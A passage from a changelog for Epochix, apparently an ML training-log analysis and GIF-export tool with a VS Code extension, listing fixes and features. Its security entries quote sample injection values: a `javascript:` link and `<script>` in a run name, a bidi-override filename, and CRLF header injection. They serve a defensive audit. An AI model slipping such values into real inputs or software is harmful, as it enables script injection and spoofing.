- `UNIT_BOUNDED_METRICS` and `is_unit_bounded()` now live in
  `story_engine/grade.py`, which already owns metric semantics. `gif_export`
  had its own copy of the same list — two copies of "which metrics are
  bounded" is exactly how the parsers drifted.

### Verified

Two live trainings driven concurrently — 120 interleaved events, deliberately
far-apart value ranges — showed no cross-contamination, no lock errors and no
engine-map collisions. Each run kept its own series.

---

## [0.5.71] — 2026-07-30

### Fixed

- **The comparison narrative was empty on every real run.** "Explain WHY one
  run beat another" returned an empty string — worse than returning something
  wrong, because the feature looked *absent* rather than broken, and an empty
  string is exactly what the schema documents for "cannot be compared".

  Same root cause as 0.5.70: `trajectory_from_frames` refuses frames that
  carry a value without naming the metric, which is every run written before
  that name was stored on the frame. The run record still knows, so the
  comparison route now passes it.

  On two real 25-epoch runs it now says what it was built to say: which
  finished ahead, that one peaked at epoch 6 and ended worse, and that
  stopping at its best would have left a gap of 0.4273 instead of 0.5432.

### Known

- When two runs share a name the narrative reads "X finished ahead of X".
  Correct, but hard to follow — it needs to disambiguate.

---

## [0.5.70] — 2026-07-30

### Fixed

- **The default GIF export failed on real runs.** A run whose story frames
  carry a value but no metric name — every run written before that name was
  stored on the frame — was refused with "no metric series to animate", while
  `?metric=` and `?chart=overlay` on the *same run* worked. The run record
  still knows which metric it is and the events still hold the series, so the
  default path now reads from those instead of discarding data that is plainly
  present.

  Found by walking the whole export surface against a real 25-epoch run rather
  than a fixture: seven routes returned 200 and the most-used one returned 400.

  A run that declares a primary metric it never logged still fails, but in its
  own words. Falling through to "no series named val_loss" would answer a
  question the caller never asked — they requested the default.

---

## [0.5.69] — 2026-07-30

### Added

- **A second chart kind: the train-vs-validation overlay.** Every GIF until now
  was one curve, and one curve cannot show a gap — which is the thing people
  most want a picture of.

  ```
  epochix export <run> --format gif --chart overlay
  GET /api/export/{run_id}/gif?chart=overlay
  ```

  Three decisions, each of which could have gone the other way:

  - **Both series share one axis.** Scaling them separately would make a
    widening gap look constant, which is the one thing this chart exists to
    reveal.
  - **The marker sits on the best *validation* epoch**, not the last one.
    "It peaked at 12 and you trained to 25" is the actionable part; the final
    number is not.
  - **A run with only one side is refused, and told what it does have.** The
    default test fixture logs `train_loss` with `val_accuracy` — deliberately
    not a pair, because loss against accuracy on one axis is nonsense units.

  Run against a real 25-epoch run it does its job immediately: train loss
  falls to 5.48 while validation bottoms out near epoch 12 and never improves,
  ending at 38.40.

---

## [0.5.68] — 2026-07-30

### Added

- **`epochix race`** — the comparison race from a terminal, which until now
  existed only as an HTTP route:

  ```
  epochix race <run-a> <run-b> [--metric MAE] [--output race.gif]
  ```

### Fixed

- **Long run names ran through their own scores in the race legend.** The label
  was cut at a fixed 22 characters, which cannot know how wide a glyph is —
  two real runs both called `gazenet-gazecapture-24subj` overlapped the values
  beside them. The label is now trimmed to the room actually left after the
  score, measured with the font.

  Found by racing two real runs from the developer's own database. The
  synthetic fixtures used short names like `baseline` and `tuned`, which is
  exactly the shape of input that hides this.

---

## [0.5.67] — 2026-07-30

### Fixed

- **The Open in Browser button did not appear.** Shipped in 0.5.66 and invisible
  in the Runs sidebar: the link label carried a codicon,
  `[$(link-external) Open in Browser](command:…)`, and a `$(icon)` inside a
  link label is not the same parse path as one in plain text. The link failed
  to parse and was dropped without a word, while every other line rendered
  normally.

  The label is now plain text, matching the four links that always worked.
  (`▶ Try a Demo Run` was never affected — that is a literal character, not a
  codicon.)

---

## [0.5.66] — 2026-07-30

### Added

- **Open in Browser**, in the Runs sidebar and the command palette. It
  deep-links to the run currently on screen, or the run list when there is
  none.

  The webview is convenient but constrained — it blocks downloads outright,
  and exports have to be bounced out through the extension host to land
  anywhere. A browser has none of that, so this is both a convenience and the
  dependable way out when the panel cannot do what you need.

  Without a Python engine there is nothing to open — no HTTP server exists —
  so it says that and offers the install instructions rather than failing
  silently.

---

## [0.5.65] — 2026-07-30

### Fixed

- **The extension could still only export one GIF.** 0.5.64 added the metric
  picker but gated it on running in a plain browser, so inside VS Code the
  export menu went straight to the primary metric — the other series stayed
  unreachable there.

  The gate was wrong about what the webview blocks. It blocks *downloads*;
  `fetch` works fine, which is how the picker gets its list. The picker now
  runs in all three places the dashboard lives, and the chosen metric travels
  out with the postMessage → through the iframe host bridge → to the extension,
  which appends `?metric=` to the URL it opens. Without that last hop the
  picker would have offered choices that changed nothing.

  Verified in an iframe harness matching the webview's structure: all five of
  the demo run's series are listed, and picking `val_loss` delivers
  `{format:"gif", runId:…, metric:"val_loss"}` to the host.

---

## [0.5.64] — 2026-07-29

### Added

- **The GIF options are reachable from the dashboard.** Metric choice shipped
  in 0.5.62 and the race in 0.5.63, but nothing in the UI could call either —
  the export menu still only fired the default single-run GIF. Both are now
  clickable:

  - Choosing **Animated GIF** asks which metric to animate, listing what the
    run actually recorded. Skipped when there is only one — a menu with a
    single entry is worse than no menu.
  - The comparison view has a **Download race GIF** button that uses the runs
    on screen and the metric already selected there.

### Fixed

- **A submenu that rendered and did nothing.** Found by clicking it rather
  than by reading it: the handler passed `ev.currentTarget` to the menu
  builder *after* an `await`, and `currentTarget` is null once dispatch
  completes. `getBoundingClientRect()` threw after the menu was appended but
  before its click listener was attached — so the menu appeared, looked right,
  and swallowed every click. The element is captured before the await now.

---

## [0.5.63] — 2026-07-29

### Added

- **The multi-run comparison race** — several runs animating together on one
  metric, which is the version that goes in a slide. Designed back in 0.5.48
  and unbuilt until now.

  `GET /api/export/compare/gif?runs=a,b,c&metric=val_accuracy`

  Two decisions worth stating, because both could reasonably have gone the
  other way:

  - **Curves align by epoch, not by frame.** Runs of different lengths finish
    at different moments, and that is the honest picture — a run that reached
    0.95 in 8 epochs did not do what one that took 40 did. Normalising the
    x-axis would hide exactly the thing being compared.
  - **Every run must supply the same metric.** One run's accuracy drawn beside
    another's loss is a chart that invites the wrong conclusion, so a run
    missing the series is refused by name rather than quietly dropped.

  Capped at six runs: each one multiplies the render cost, and a legend stops
  being readable well before that.

  The legend is a scoreboard — it shows what each run has reached *at that
  point in the animation*, not its final value — and it is placed in whichever
  corner the curves do not finish in. Pinned top-right it sat squarely on the
  endpoints of the two leading runs, hiding the finish of the thing being
  compared.

---

## [0.5.62] — 2026-07-29

### Added

- **Choose which metric the GIF animates.** It could only ever show the primary
  metric, because it read story frames — and frames carry the primary series
  and nothing else. The demo run records five (`val_accuracy`, `accuracy`,
  `lr`, `train_loss`, `val_loss`) and four of them were unreachable. A named
  metric now comes from the raw events instead, so any recorded series can be
  the subject.

  - CLI: `epochix export <run> --format gif --metric train_loss`
  - HTTP: `GET /api/export/{run_id}/gif?metric=train_loss`
  - `GET /api/export/{run_id}/gif/metrics` lists the choices, so a picker
    doesn't have to guess.

  An unknown metric names the alternatives rather than just failing.

### Fixed

- **A loss axis was floored at −0.197.** Found by rendering `train_loss` and
  looking at it. Padding is what stops a curve gluing itself to the frame
  edge, but here it put a negative number under a quantity that is never
  negative — the same fault as the accuracy axis that once topped 1.007, and
  as the 123.6% before that. The bounds calculation is now its own function
  with the rule stated and tested: padding may not leave the metric's domain.

---

## [0.5.61] — 2026-07-29

### Added

- **The Epochix mark now rides in the GIF watermark**, set beside the
  `epochix.dev` wordmark so the two read as one lockup rather than as two
  strays in a corner. The GIF is the artefact that travels — it gets posted,
  embedded and screenshotted away from anything else — so the mark belongs on
  it.

  The mark is vendored into the wheel as `epochix/_brand/mark.png` from
  `asset/epochix_mark_512.png`, decoded and scaled once per export rather than
  once per frame. It composites with its own alpha, so the rounded edges stay
  clean against the dark background. A checkout without the vendored asset
  still exports — the watermark simply falls back to the wordmark alone.

---

## [0.5.60] — 2026-07-29

### Fixed

- **The learning curve drew a rising model as a falling line.** On the demo,
  accuracy climbs 0.74 → 0.98 and the story panel says so — while the chart
  showed the blue "val accuracy" line descending. The two disagreed, and the
  chart was wrong.

  Cause, and it came from 0.5.52: the extension creates the run over HTTP but
  never sent `primary_metric`, so the server applied its default of `val_loss`
  while the frames carried accuracy values. The chart reads
  `run.primary_metric` to decide orientation, saw a lower-is-better metric, and
  inverted a series that was already higher-is-better. The extension now sends
  the metric its own frames measure.

  Same shape as the 123.6% bug: the declared metric and the values disagreed.
  When those two drift apart, everything downstream is confidently wrong.

- **The chart legend always read "val accuracy"**, whatever the run's primary
  metric actually was — labelling MAE or perplexity as accuracy, with nothing
  to reveal it. It now shows the real metric.

- **The loss line is inverted, and never said so.** It is deliberately drawn
  upside down so falling loss reads as rising quality, but the legend said only
  "val loss" — so a rising line looked like loss increasing. The legend now
  reads "val loss (inverted — ↑ = lower loss)".

---

## [0.5.59] — 2026-07-29

### Fixed

- **`epochix[all]` did not include GIF export.** The `all` extra expanded to
  `pdf,lightning,hf,llm` — so installing the extra that means "everything"
  still left the GIF button unable to work. It now includes `gif`.

- **A failed export was saved to disk as a JSON file.** An `<a href>` cannot
  read a status code, so a 501 (`gif` extra not installed) or a 400 (run has
  no metric series) downloaded the error body instead of reporting it. The
  dashboard now fetches first, shows the server's own message when the request
  fails, and only downloads on success — using the filename the server chose.

### Notes

`pip install epochix` remains the normal install. The `gif` extra is only
Pillow, and only GIF export needs it; every other format works without it.

---

## [0.5.58] — 2026-07-29

### Fixed

- **The ReDoS regression tests measured how busy the CI runner was.** They
  asserted a flat 1.0 s wall-clock budget; a Windows runner took 2.44 s on
  input that parses in 0.041 s locally, and CI went red on two releases in a
  row with nothing wrong in the parser.

  Catastrophic backtracking is *superlinear growth*, not slowness, and that
  distinction is what the test now measures: quadruple the input and compare.
  A linear scan grows ~4x and a quadratic blow-up ~16x, and the ratio holds
  however slow the hardware is. Confirmed against the original defect — the
  bounded regex in the code today scales 3.9x, the unbounded one it replaced
  scales 15.8x and is caught.

  The remaining absolute-time checks are now documented as hang guards with a
  20 s ceiling, since the bugs they cover took ten seconds or more.

Nothing in the parser changed; it was never slow.

---

## [0.5.57] — 2026-07-29

### Fixed

- **A test fixture wrote to the developer's real run database.** The tests
  added in 0.5.53 set `EPOCHIX_DB_PATH` to point at a temp file — but the
  settings field is `db`, so that env var was ignored entirely and every one of
  those tests ran against whatever database the machine actually uses. It also
  left an on-disk SQLite handle open, which is what turned the Windows CI job
  red. The fixture now uses `Settings(db=":memory:")`, matching the pattern
  already established in `tests/integration/test_api.py`.

  Green on both paths: 511 tests with `--extra dev` alone (what CI runs) and
  527 with the `gif` extra.

---

## [0.5.56] — 2026-07-29

### Fixed

- **Export still did nothing inside the VS Code extension.** 0.5.55 fixed the
  browser by switching to an `<a download>` click, and I verified it in a
  browser — but in the extension the dashboard runs inside the webview's
  **iframe**, and a VS Code webview blocks downloads outright. The anchor click
  was discarded silently, so the menu opened and no file ever arrived. Two
  different environments; only one of them had been tested.

  The iframe is a separate document with no `acquireVsCodeApi` of its own, so
  its only way out is `postMessage` to its parent. The webview host now listens
  for that and forwards it to the extension, which opens the export URL in a
  real browser where the download can land. Verified with an iframe harness
  reproducing the webview's structure: clicking "Animated GIF" inside the frame
  delivers `{type:"export", format:"gif", runId:…}` to the parent.

---

## [0.5.55] — 2026-07-29

### Fixed

- **Export did nothing when you clicked a format.** The menu opened and the
  server answered correctly — verified from the page itself: GIF 104 KB, HTML
  183 KB, JSON 51 KB, Markdown 830 B, all 200 — but the download never
  surfaced. Every export route replies `Content-Disposition: attachment`, and
  `window.open` on an attachment spawns a tab that immediately aborts its own
  navigation (200 OK, then `ERR_ABORTED`). Depending on the browser and its
  popup blocking that is a blank flash, a silent download, or nothing at all;
  inside an embedded browser it is reliably nothing. Downloads now go through a
  temporary `<a download>` click, which downloads in place with no popup.

  Found by driving the actual dashboard in a browser and clicking the button,
  which is how the last several of these should have been found.

---

## [0.5.54] — 2026-07-29

### Fixed

- **The extension could block VS Code's own updater.** The sidecar was spawned
  with no `cwd`, so it inherited the extension host's working directory — on
  Windows, the VS Code *installation* folder. A running process holds a lock on
  its own working directory, which is enough to make the updater fail with
  "the process cannot access the file because it is being used by another
  process". It now starts in the system temp directory. An editor extension
  must not be able to stop the editor updating itself.

- **The sidecar could outlive VS Code.** `ChildProcess.kill()` signals only the
  direct child, and `dispose()` never runs at all if the host dies abruptly. An
  orphaned `epochix serve` was observed still running on a machine with no
  `Code.exe` left — holding its cwd and its port indefinitely. Disposal now
  takes down the whole tree with `taskkill /T /F` on Windows.

---

## [0.5.53] — 2026-07-29

### Fixed

- **"No architecture to display" for a log that plainly had one.** 0.5.52 moved
  parsing into the extension, which meant the server no longer read the file —
  and there was no way to hand the model summary over, because
  `RunCreateRequest` had no field for it. `demo.log` carries a full Keras
  summary (8 layers, 53,002 params) and the Network State panel still showed
  the empty state. Run creation now accepts `architecture`, stores it in
  `run.config` and broadcasts it exactly as the SDK path in `pipeline.py` does,
  and the extension sends what it parsed.

- **The export button only ever produced JSON**, and inside the VS Code webview
  it did nothing at all — the CSP is `default-src 'none'`, so a relative
  `window.open` is silently dropped. It now offers every format the server
  serves and routes through the extension host when running in the webview.

- **Export from the extension always 404'd.** `_handleExport` sent the literal
  string `"current"` as the run id, on the assumption that the server tracked
  an active run. It does not. The panel now remembers the id the sidecar
  assigned, and says so plainly when a run was never persisted.

### Added

- **`GET /api/export/{run_id}/gif`.** `build_gif` had worked since 0.5.48 and
  was reachable from the CLI, but no HTTP route served it — so no button in any
  UI could have called it, which is why there was no GIF option to find.
  Returns `image/gif`, 501 without the `gif` extra, and 400 (not 500) for a run
  with nothing to animate.

- **A format menu on the export button** — Standalone HTML, Animated GIF, PDF,
  Markdown, JSON.

### Notes

The multi-run comparison *race* — an animated GIF across several runs for
presentations — is still not built. `/compare` renders its static chart, and
the single-run GIF is what exists today.

---

## [0.5.52] — 2026-07-29

### Fixed

- **The VS Code sidecar never worked.** Opening a log with the Python engine
  installed always fell back to the built-in engine with "could not reach the
  Python engine (No run_id in response)", so saved run history was silently
  lost on every install.

  The extension POSTed the log's path to `/api/parse` — an endpoint that was
  never implemented. The server answered 404, and a 404 body
  (`{"detail":"Not Found"}`) is valid JSON: the client's `JSON.parse` succeeded,
  found no `run_id`, and reported the failure as an unreachable engine. The
  client also never checked `res.statusCode`, so every HTTP error looked
  identical.

  The extension now parses locally and persists through the endpoints that
  exist — `POST /api/runs`, then `POST /api/runs/{run_id}/event`. Sending the
  parsed data rather than the path is the better shape anyway: the extension
  already reads the file, so the server needs no route that opens an arbitrary
  path on the host.

- **A failed sidecar call now names its own cause** (`POST /api/x → HTTP 404`)
  instead of reporting every error as a missing `run_id`.

### Added

- `tests/unit/test_extension_server_contract.py` — asserts every `/api` URL in
  the extension resolves to a real route in the app's OpenAPI schema. Verified
  to fail on the original bug before being committed.

  The existing suite missed this for a reason worth recording: the sidecar test
  *mocks* `parseLogFile`, so it exercised the fallback while stubbing out the
  call that was broken. A green test for a degraded path is not evidence the
  primary path works.

---

## [0.5.51] — 2026-07-28

### Security

Completes the 0.5.50 audit by widening it past the export/render surface to
every place the library touches the host.

- **A run id could inject a response header.** The export routes echoed
  `run_id` straight into `Content-Disposition`. A quote ends the filename
  value; a CRLF ends the header. This was safe only *indirectly* — the API
  constrains the charset at run creation — but a run inserted through the CLI
  or SDK carries whatever id it was given, so the id is now sanitised at the
  point of use rather than trusted to have been checked upstream.

Audited in this pass and found already correct, so unchanged:

- **The SSH ingester** builds `argv` for `create_subprocess_exec` (never a
  shell), `shlex.quote`s the remote path, and explicitly rejects a `-`-leading
  target so it cannot reach ssh's option parser.
- **The LLM fallback parser cannot silently exfiltrate a training log**:
  `llm_enabled` defaults to `False`, `sniff()` always returns `0.0`, and
  `is_available()` requires an explicitly configured URL or key — a localhost
  Ollama default deliberately does not count as configured.
- **No archive extraction and no unsafe deserialisation** anywhere in the
  package: no `zipfile`/`tarfile`/`extractall`, no `torch.load`, `pickle`,
  `joblib`, `marshal` or `dill`, so there is no zip-slip or gadget-chain
  surface to guard.
- **The WebSocket is token-gated**, and the ingest models bound every string
  and numeric field.

---

## [0.5.50] — 2026-07-28

### Security

A training log is untrusted input. It is written by a process that, on a shared
box or in a repo you cloned, you did not necessarily control — and the run name
it yields then crosses into an image rasteriser, a Markdown document and an
HTML page. This release closes the places where that name stopped being text.

- **GIF export could be made to exhaust memory.** `build_gif` took `width` and
  `height` straight from the caller with no bound. A 20000×20000 request is
  ~1.2 GB *per frame* across dozens of frames; it never returned. Dimensions are
  now clamped to 320–2400 and `fps` to 1–30, before anything is allocated.
  `build_gif` is a public function and is due to become reachable over HTTP, so
  a caller-supplied size must never decide an allocation.
- **A run name could disguise itself in a GIF.** Control characters and Unicode
  bidi overrides passed through to the canvas — `safe<U+202E>gnp.exe` renders as
  `safeexe.gnp`, a label that lies about what it is. Names are now stripped of
  the `Cc`/`Cf` categories, whitespace-collapsed and capped at 80 characters.
- **A run name could inject markup into a Markdown export.** A name like
  `[click](javascript:alert(1))` exported as a working link, `<script>` survived
  into any renderer allowing inline HTML, and a bare `|` silently restructured
  the metrics table. Names and metric keys are now escaped for the context they
  land in — backslash escapes outside code spans, backtick removal inside them,
  since a backslash means nothing between backticks.
- **Non-finite metric values could hang the rasteriser.** A diverged run stores
  NaN/Inf, which propagated into pixel coordinates. They are now filtered out.

Also fixed: a 100k-character run name took 4.6 s to render. It now takes 0.58 s.

Audited and found already correct, so unchanged: the HTML exporter's `<script>`
data island (escapes `<`, `>`, `&`), the dashboard's `innerHTML` sinks (all
`_esc`-wrapped), the SQLite layer (its only interpolated identifiers are
hardcoded literals), and the default same-origin CORS posture.

### Added

- Two adversarial test files — `test_gif_export_hardening.py` and
  `test_export_injection.py` — asserting each property above.

---

## [0.5.49] — 2026-07-27

### Fixed

- **0.5.48 turned the type-check job red.** `mypy --strict` passed locally
  because Pillow was installed there, but CI type-checks with `--extra dev`
  only, where the optional `gif` dependency is absent and the `PIL` import
  cannot resolve. Added the same `ignore_missing_imports` override the other
  optional integrations already use.

  Verified by reproducing CI's environment exactly — syncing *without* the
  extra — rather than trusting a local pass.

---

## [0.5.48] — 2026-07-27

### Added

- **`--format gif`** — an animated learning curve you can post. The run's
  primary metric draws itself epoch by epoch and settles on a final frame
  carrying the run name, the metric, the final value and the grade, because
  that frame is what most platforms show as the still preview.

  ```bash
  pip install 'epochix[gif]'
  epochix export <run_id> --format gif --output run.gif
  ```

  Rendered **server-side with Pillow**, deliberately: capturing the live canvas
  would make the CLI depend on a headless browser, which is slow, fragile in CI
  and impossible on a machine with no display.

  Design decisions worth knowing:

  - **Fixed frame budget.** A 20-epoch and a 2000-epoch run produce animations
    of the same length; long runs are subsampled, and the last frame always
    shows the complete curve.
  - **Flat palette.** GIF quantises to 256 colours and the dashboard's
    gradients band badly, so the export has its own solid-colour theme — which
    also reads better at the size these are actually viewed.
  - **Bounded metrics keep an honest axis.** Padding the range once topped an
    accuracy axis at **1.007**, a value no model can reach. Metrics that live
    in [0, 1] are clamped; unbounded ones are not, or their curve would be
    crushed.
  - One metric only. A run whose early frames measured something else cannot
    produce a curve that joins a loss to an accuracy.

  Missing the extra exits 1 with an actionable message and no traceback, the
  same as `[pdf]`.

---

## [0.5.47] — 2026-07-27

0.5.46 recognised twenty new metrics. It turned out only one of them could
actually affect anything.

### Fixed

- **A recognised metric could not reach the grade.** Only segmentation was
  wired into task detection and primary-metric selection, so the other
  nineteen parsed, charted, and then had no effect. A run whose MAPE improved
  from 0.31 to 0.08 and one whose MAPE *worsened* from 0.08 to 0.31 both came
  back `task=custom, primary=val_loss, grade=D` — indistinguishable. AUC, R²,
  MAPE, PSNR, SSIM, WER, CER, BPC, top-5 accuracy and mAP75 now have task
  signals and can be a run's primary metric.

- **R² was graded backwards.** Direction was decided per *task*, and R² lives
  in `regression` alongside error metrics, so the task-level answer said
  "lower is better" and an improving run scored *worse* than a worsening one.
  Direction is a property of the metric, so the metric's own answer now wins
  and the task is only the fallback.

- **PSNR and WER were graded against a scale built for something else.** The
  `generative` bands are calibrated for FID and the `nlp` bands for
  perplexity, so both graded A+ whichever way they moved. A run whose primary
  metric is not its task's canonical one is now graded on improvement from
  baseline instead of against thresholds that do not apply to it.

Ten metrics are covered by a new test that runs each one improving *and*
worsening and requires the grades to differ in the right direction — the check
that exposed all three faults.

---

## [0.5.46] — 2026-07-27

Coverage, measured and then closed. 22 of 23 metrics that appear routinely in
real logs were unrecognised and fell into the generic `custom` bucket.

### Added

- **Segmentation is a supported task.** IoU, mIoU, Dice, Jaccard and pixel
  accuracy previously all landed in `custom`, so a U-Net run was graded on the
  generic trajectory scale with no idea what it measured. It now detects as
  segmentation, takes mIoU/IoU/Dice as its primary metric, gets its own phase
  narratives in English, Persian and French, and is graded on a scale
  appropriate to IoU — where 0.75 is a strong result, not the mediocre one the
  accuracy bands would have called it.

- **47 canonical metric keys, up from 27** (103 aliases, up from 58): AUC and
  PR-AUC, top-5 accuracy, specificity, R², MAPE, PSNR, SSIM, LPIPS, WER, CER,
  BPC, NDCG, MRR, mAP75 and gradient norm.

### Fixed

- **`MAPE` was classified as higher-is-better.** It is an error metric, so a
  model whose percentage error grew would have been graded as improving. The
  direction table now matches exact canonical keys before falling back to
  substring hints, which is what got this one backwards.

- **The extension diverged from Python on split metrics.** `canonicalise` had
  no prefix handling, so `val_iou` never reached `IoU` and a segmentation log
  produced **zero frames** in the extension while working correctly through the
  Python package. It also demanded one exact primary key per task, so a run
  logging `IoU` but not `mIoU` rendered nothing; it now walks the same
  preference list Python does. Both sides now agree: 10 frames, grade A−, on
  the same log.

---

## [0.5.45] — 2026-07-27

The rest of the audit: the remaining quantitative visuals, checked against what
they actually compute.

### Fixed

- **Radar axes were mislabelled.** An axis reading `1 − MAE` plotted
  `1 − MAE/30`; `1 − Perplexity` plotted `1 − PPL/200`. A reader backing the
  metric out of the chart would be wrong by the scale factor. An unbounded
  metric needs *some* reference to reach a 0–1 axis, and these references are a
  judgement call — so the divisor is now part of the label
  (`1 − MAE/30`, `1 − PPL/200`, `1 − EER/0.5`, `1 − box_loss/4`).

- **The grade never said what it does not know.** It is an absolute threshold
  per task type, so 85% on MNIST and 85% on ImageNet grade identically. The
  hero panel now states that, and points at the parts that *are* reliable — the
  trend and the best-epoch call. Localised to Persian and French.

### Checked and found sound — no change needed

- **Phase boundaries.** These are gated on real improvement, not the clock: a
  run stuck at chance level stays in "learning" through epoch 20 rather than
  marching to "mastering". Verified by driving `compute_phase` with a
  plateaued and a healthy series. *(An earlier note in this project claimed
  otherwise; that claim was wrong.)*

- **Network-state node brightness.** Uses real captured activations when the
  SDK recorded them, and when it did not, the legend says
  "schematic · illustrative, not measured weights". A labelled schematic is
  honest; this one is labelled.

---

## [0.5.44] — 2026-07-27

An audit of the diagnostics formulas, prompted by a fair question: are these
numbers actually sound? Four were not.

### Fixed

- **The stability metric measured the learning trend, not instability.** It took
  σ of the first differences of the loss — but in a healthy run those
  differences are dominated by the loss legitimately falling. On our own demo it
  scored a textbook-clean run at 47% ("noisy"), which is *worse* than a
  deliberately noisy version of the same run at 46%. The metric was
  **non-monotonic in the thing it claimed to measure.** It now differences twice
  to cancel the trend (÷√2 for the variance that differencing doubles), which
  puts the clean run at 12% and the noisy one at 38% — the right way round.

- **The overfitting ratio exploded as the model fitted.** Dividing the
  train/val gap by the *training loss* means a run at train 0.01 / val 0.02 —
  an excellent result — scores 100% and reads "it memorises training data".
  The gap is now normalised by the mean level of the two losses, so the ratio
  stays meaningful as both approach zero.

- **"Diverging — try a lower learning rate" was usually the wrong advice.** A
  rising *validation* loss while training loss still falls is overfitting, and
  the fix is to stop earlier, not to change the step size. Only when both are
  rising is the learning rate the likely cause. The two cases are now
  distinguished and told apart in the text.

- **The health score is a composite, not a measurement.** It is a weighted blend
  of the four verdicts with weights that are a judgement call, and it looked
  like an instrument reading. It now says so on the card.

---

## [0.5.43] — 2026-07-27

### Added

- **Comparison now explains itself.** Overlaying two curves is what every tool
  does; saying what the overlay *means* is the part that was missing. `compare`
  and `GET /api/compare` now return a narrative built from facts the engine
  already tracks:

  > lower-lr finished ahead of baseline: 0.8970 against 0.8460 (val_accuracy).
  > baseline peaked at 0.8650 on epoch 7 and ended worse, at 0.8460. Had it
  > stopped at its best the gap would have been 0.0320 rather than 0.0510.
  > lower-lr was still improving when it stopped, so its result is probably not
  > its ceiling.

  Localised to Persian and French, with a test asserting every translation
  keeps the same placeholders — a locale that drops one would otherwise fail
  silently while English passed.

  Three honesty rules are enforced by tests rather than by convention:

  - Runs measured on **different primary metrics are refused**, not compared.
  - A gap **no larger than the runs' own epoch-to-epoch movement** is reported
    as no meaningful difference. Two seeds of one config must not produce a
    winner.
  - Nothing claims causation. It reports what the curves did; it does not blame
    a hyperparameter for it.

  Early frames that predate task detection are dropped from a trajectory, so a
  comparison can never join a loss to an accuracy — the 0.5.30 lesson applied
  to a second surface.

---

## [0.5.42] — 2026-07-27

"Diagnostics appear once metrics arrive…" — they never did.

### Fixed

- **Without the Python package, half the dashboard was permanently empty.** The
  extension sent story frames and nothing else: there was no `metrics` message
  in the protocol at all. Training Diagnostics, Metric Spread, Value Histograms
  and the learning-rate chart all read `store.metrics`, so on the bundled demo
  they showed their empty state forever. The standalone engine now exposes its
  metric events in the same shape as the server's `/api/metrics`, and sends
  them incrementally as parsing proceeds as well as with `init`.

- **`Total params: 53,002` was charted as a metric worth 53.** The comma
  truncated it. The Python parsers stopped doing this in 0.5.39, but the
  TypeScript parsers kept their own skip lists — `keras.ts` knew only
  `s`/`ms`/`us` — so the extension still did. Both sides now share one table
  (`_never_metrics.py` / `neverMetrics.ts`).

- **The extension merged training accuracy into validation accuracy.** Its
  canonical map aliased `accuracy` → `val_accuracy`, so a 20-epoch run produced
  40 "val_accuracy" points, half of them training numbers plotted as
  validation. They are now distinct, matching the Python normaliser.

---

## [0.5.41] — 2026-07-27

Three display faults, reported from a screenshot.

### Fixed

- **The phase journey drew every phase twice.** `init` replays the whole frame
  snapshot, but the webview bridge cleared `metrics` and `architecture` and left
  `frames` alone — so any repeated ready handshake appended the run on top of
  itself, and the ribbon showed `ep 1, 2–7, 8–13, 14–20` followed by the same
  four again. `init` now resets the stream, and `pushFrame` ignores a `seq` it
  already holds, which also covers a reconnect replaying from `last_seq`.

- **The sidebar sparkline charted two different metrics as one line.** It
  plotted `primary_metric_value` across frames without checking
  `primary_metric` — the field added in 0.5.30 precisely because an early frame
  can predate task detection. On the bundled demo that meant frame 1's training
  `accuracy` was joined to nineteen frames of `val_accuracy`. It now plots only
  the metric most frames actually measured.

- **The sparkline stated no scale.** It auto-scales to its own min and max with
  no axis, so a 0.7-point wobble and a total collapse draw an identical shape.
  It now carries the band it was scaled to (`0.838 – 0.989`) beneath it and in
  its accessible label, so the shape reads as relative rather than absolute.

- **Phase labels truncated to "A…" when a phase was short.** Segments were
  sized purely by epoch share, so a one-epoch phase became a sliver with an
  unreadable name. Segments now have a legible minimum width and the ribbon
  scrolls horizontally instead — verified at 375 px that the labels stay whole,
  the ribbon scrolls, and the page itself does not overflow sideways.

---

## [0.5.40] — 2026-07-27

0.5.39 added architecture detection to the standalone engine and it still did
not appear. Two bugs downstream of it, both found by running the published
extension rather than the code.

### Fixed

- **The parse latched on the first layer.** A log is read line by line, so the
  first successful parse of a model summary sees exactly *one* row — and that
  result was kept, discarding the seven layers still streaming in. An
  eight-layer network was reported as a one-layer network. The scan now keeps
  the longest parse across the whole window instead of stopping at the first
  success.
- **The architecture message could arrive before anyone was listening.** It was
  posted on its own, but the webview only attaches its message handler after
  the `ready` handshake, so an early post was dropped. It now also rides along
  in the `init` payload, which is sent in response to `ready`.

---

## [0.5.39] — 2026-07-27

The demo is the first thing anyone sees, and three separate things were wrong
with it.

### Fixed

- **The standalone engine had no architecture support at all.** The Network
  State panel read "no architecture to display" for every log, including our
  own demo — whose first twelve lines are a Keras model summary. The demo
  command's comment even claimed the panel "lights up". It does now: a new
  TypeScript parser reads Keras `model.summary()` and torch `print(model)`,
  and the layers reach the webview over a new `architecture` message.

  A torch repr carries no parameter counts, so those layers report the count as
  *unknown* rather than as `0`.

- **`Total params: 462,410` was charted as a metric worth 462.** The comma
  truncated it, and the Keras parser kept its own three-entry skip list that
  knew nothing about model summaries — so the bundled demo shipped with a
  fabricated flat series on its chart. Every parser now shares one
  `NEVER_METRICS` table, so a key filtered in one cannot leak through another.

### Changed

- **A better demo.** The old log had 11 epochs, no learning-rate schedule, and
  a truncated summary. The new one comes from an actual training run — a small
  CNN on scikit-learn's `digits`, 1797 real handwritten images — and gives 20
  epochs, a real cosine LR schedule so the LR chart renders, 8 layers totalling
  53,002 real parameters, and a final 98.0% validation accuracy. The script
  that produced it ships alongside as `media/demo_source.py`, so every number
  is reproducible rather than asserted.

---

## [0.5.38] — 2026-07-27

Follow-up from re-running the cold install test against 0.5.37.

### Fixed

- **The install hint fired in untrusted folders, where it was wrong.** With
  0.5.37 correctly declining to start the sidecar in an untrusted folder, the
  "install the `epochix` Python package" notification appeared for users who
  already had it installed — the reason was trust, not absence. Worse, it set
  the one-shot dismissal flag, so the genuinely useful hint would never appear
  again after the folder was trusted. It is now skipped entirely while a folder
  is untrusted.
- The hint's "Install guide" button pointed at a GitHub README anchor; it now
  opens <https://epochix.dev/quickstart/>.

---

## [0.5.37] — 2026-07-27

Found by installing the published extension on a clean machine and clicking the
onboarding button, rather than testing the code that implements it.

### Fixed

- **The extension was invisible in a new folder.** VS Code opens any folder a
  user has not trusted in Restricted Mode, and an extension that does not
  declare `capabilities.untrustedWorkspaces` is disabled there. So a newcomer
  who installed Epochix and opened their project saw no activity-bar icon and
  no "Try a Demo Run" button at all. The extension now declares `limited`
  support and works in an untrusted folder using its built-in engine.

  It deliberately does **not** claim full support: starting the Python sidecar
  means executing an interpreter that may have been resolved from the folder
  itself, and a hostile repository can ship a `.venv`. Untrusted folders get
  the standalone engine, which is pure JavaScript in the extension host.

- **A stale Python package silently downgraded the whole product.** The
